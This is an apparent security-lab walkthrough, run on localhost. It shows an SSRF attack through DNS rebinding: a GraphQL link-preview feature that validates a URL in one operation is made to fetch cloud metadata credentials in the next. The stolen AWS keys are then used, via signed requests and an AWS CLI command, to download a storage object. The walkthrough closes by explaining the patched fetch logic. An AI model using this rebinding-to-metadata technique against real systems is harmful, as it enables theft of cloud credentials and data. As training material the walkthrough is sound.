# GQL-07 · Validated in one operation, fetched in the next

**Account:** `maya.chen` (Larkspur Logistics, Owner) · **App:** http://127.0.0.1:9080 · **Dashboard:** http://127.0.0.1:9090

## 1. See the two operations

With an API key from **Settings → API keys**, send a batch (a JSON array) to `/graphql`:

```json
[
  {"query": "query V($u: String!) { validateLink(url: $u) { host allowed reason } }",
   "variables": {"u": "http://www.northwind-news.example/articles/carrier-rates-q1"}},
  {"query": "query P($u: String!) { previewLink(url: $u) { title contentType excerpt } }",
   "variables": {"u": "http://www.northwind-news.example/articles/carrier-rates-q1"}}
]
```

`validateLink` answers `allowed: true, reason: "public"`; `previewLink` returns the article's card and excerpt.
Try `http://169.254.169.254/latest/meta-data/` instead: `validateLink` says `allowed: false`, and `previewLink`
alone refuses with *We couldn't fetch that URL.*

## 2. Use a name that changes its answer

The dashboard's DNS page documents rebinding names:
`<label>.<a-b-c-d>.<w-x-y-z>.rebind.oast.test` answers `a.b.c.d` to the first lookup and `w.x.y.z` to every later
one, with a TTL of 0. Pick a fresh label, for example
`m1.203-0-113-10.169-254-169-254.rebind.oast.test`.

Send the same batch with `http://m1.203-0-113-10.169-254-169-254.rebind.oast.test/latest/meta-data/iam/security-credentials/`:

1. `validateLink` resolves the name (first lookup: `203.0.113.10`, public) and the verdict `allowed` is stored for
   the name for the rest of the request.
2. `previewLink` finds the verdict and fetches without checking; `requests` resolves the name again (second lookup:
   `169.254.169.254`) and the excerpt is the role name, `nexalink-previews-svc`.

Repeat with a new label and the path `/latest/meta-data/iam/security-credentials/nexalink-previews-svc`. The
excerpt is a JSON document with `AccessKeyId`, `SecretAccessKey` and `Token`.

## 3. Use the credentials

Sign requests to the storage API (through the gateway, `http://127.0.0.1:9080/storage/`) with AWS Signature
Version 4, region `eu-west-2`, service `s3`, sending the session token as `x-amz-security-token`:

1. `GET /storage/nexalink-preview-cache?list-type=2` lists the objects; the newest is
   `cache/2026-12-23/previews.json`.
2. `GET /storage/nexalink-preview-cache/cache/2026-12-23/previews.json` downloads it. The dashboard marks the lab
   solved.

With the AWS CLI: `aws --endpoint-url http://127.0.0.1:9080/storage s3 cp s3://nexalink-preview-cache/cache/2026-12-23/previews.json -`
(after `aws configure` with the three values, region `eu-west-2`).

## 4. What the patched build does

`previewLink` ignores any earlier verdict: `safe_fetch` resolves the name itself, checks the address it gets and
connects to that address. In the attack the second lookup answers `169.254.169.254`, which is refused, so the
metadata service never sees a request. The dashboard shows the attempt as blocked.
